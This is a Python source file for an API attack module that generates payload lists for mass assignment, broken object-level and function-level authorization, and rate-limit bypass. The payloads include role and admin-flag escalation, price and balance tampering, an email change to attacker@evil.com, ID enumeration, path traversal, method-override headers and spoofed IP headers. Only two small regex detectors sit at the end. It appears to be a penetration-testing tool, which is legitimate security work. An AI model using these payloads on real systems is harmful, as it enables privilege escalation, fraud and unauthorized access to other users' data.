import re
from typing import Dict, List, Any


class APIMassAssignExploits:
    """API Security (BOLA/BFLA) and Mass Assignment exploits."""

    def generate_mass_assignment_payloads(self) -> List[Dict]:
        return [
            {'name': 'Role escalation', 'payload': '{"username":"user","role":"admin"}', 'severity': 'CRITICAL', 'type': 'mass_assignment'},
            {'name': 'Admin flag injection', 'payload': '{"username":"user","isAdmin":true,"is_admin":1}', 'severity': 'CRITICAL', 'type': 'mass_assignment'},
            {'name': 'Price manipulation', 'payload': '{"product_id":1,"price":0,"discount":100}', 'severity': 'CRITICAL', 'type': 'mass_assignment'},
            {'name': 'Balance manipulation', 'payload': '{"user_id":1,"balance":999999}', 'severity': 'CRITICAL', 'type': 'mass_assignment'},
            {'name': 'Status manipulation', 'payload': '{"order_id":1,"status":"completed","paid":true}', 'severity': 'HIGH', 'type': 'mass_assignment'},
            {'name': 'Email change', 'payload': '{"user_id":1,"email":"attacker@evil.com"}', 'severity': 'HIGH', 'type': 'mass_assignment'},
            {'name': 'Hidden field injection', 'payload': '<input type="hidden" name="admin" value="true">', 'severity': 'HIGH', 'type': 'mass_assignment'},
        ]

    def generate_bola_payloads(self) -> List[Dict]:
        return [
            {'name': 'Sequential ID enumeration', 'payload': '/api/users/1 -> /api/users/2 -> ...', 'severity': 'HIGH', 'type': 'bola'},
            {'name': 'UUID enumeration', 'payload': 'Try common UUID formats', 'severity': 'HIGH', 'type': 'bola'},
            {'name': 'Parameter pollution', 'payload': '?user_id=1&user_id=2', 'severity': 'HIGH', 'type': 'bola'},
            {'name': 'JSON body ID manipulation', 'payload': '{"user_id": 2} instead of {"user_id": 1}', 'severity': 'HIGH', 'type': 'bola'},
            {'name': 'Path traversal in API', 'payload': '/api/users/../admin/users', 'severity': 'HIGH', 'type': 'bola'},
        ]

    def generate_bfla_payloads(self) -> List[Dict]:
        return [
            {'name': 'Admin API access', 'payload': 'GET /api/admin/users without admin token', 'severity': 'CRITICAL', 'type': 'bfla'},
            {'name': 'HTTP method override', 'payload': 'X-HTTP-Method-Override: DELETE', 'severity': 'HIGH', 'type': 'bfla'},
            {'name': 'API versioning bypass', 'payload': '/api/v1/admin (try /api/v2/admin with less restrictions)', 'severity': 'HIGH', 'type': 'bfla'},
            {'name': 'Parameter method override', 'payload': '?_method=DELETE', 'severity': 'HIGH', 'type': 'bfla'},
        ]

    def generate_rate_limit_bypass(self) -> List[Dict]:
        return [
            {'name': 'X-Forwarded-For rotation', 'headers': {'X-Forwarded-For': '1.2.3.4'}, 'severity': 'MEDIUM', 'type': 'rate_limit'},
            {'name': 'X-Real-IP spoofing', 'headers': {'X-Real-IP': '5.6.7.8'}, 'severity': 'MEDIUM', 'type': 'rate_limit'},
            {'name': 'Different User-Agent', 'headers': {'User-Agent': 'Different Agent'}, 'severity': 'LOW', 'type': 'rate_limit'},
            {'name': 'API key rotation', 'description': 'Use multiple API keys', 'severity': 'MEDIUM', 'type': 'rate_limit'},
            {'name': 'Distributed requests', 'description': 'Send from multiple IPs', 'severity': 'MEDIUM', 'type': 'rate_limit'},
        ]

    def detect_mass_assignment(self, body: str) -> List[Dict]:
        findings = []
        hidden_fields = re.findall(r'<input[^>]*type=["\']hidden["\'][^>]*name=["\']([^"\']+)["\']', body, re.I)
        interesting = [f for f in hidden_fields if any(k in f.lower() for k in ['role', 'admin', 'price', 'amount', 'level', 'permission', 'type'])]
        if interesting:
            findings.append({'type': 'mass_assignment', 'severity': 'HIGH', 'detail': f'Interesting hidden fields: {interesting}', 'confidence': 0.7})
        return findings

    def detect_bola(self, url: str, body: str) -> List[Dict]:
        findings = []
        if re.search(r'/api/\w+/\d+', url):
            findings.append({'type': 'bola_indicator', 'severity': 'MEDIUM', 'detail': 'API endpoint with numeric ID — test for BOLA', 'confidence': 0.6})
        return findings
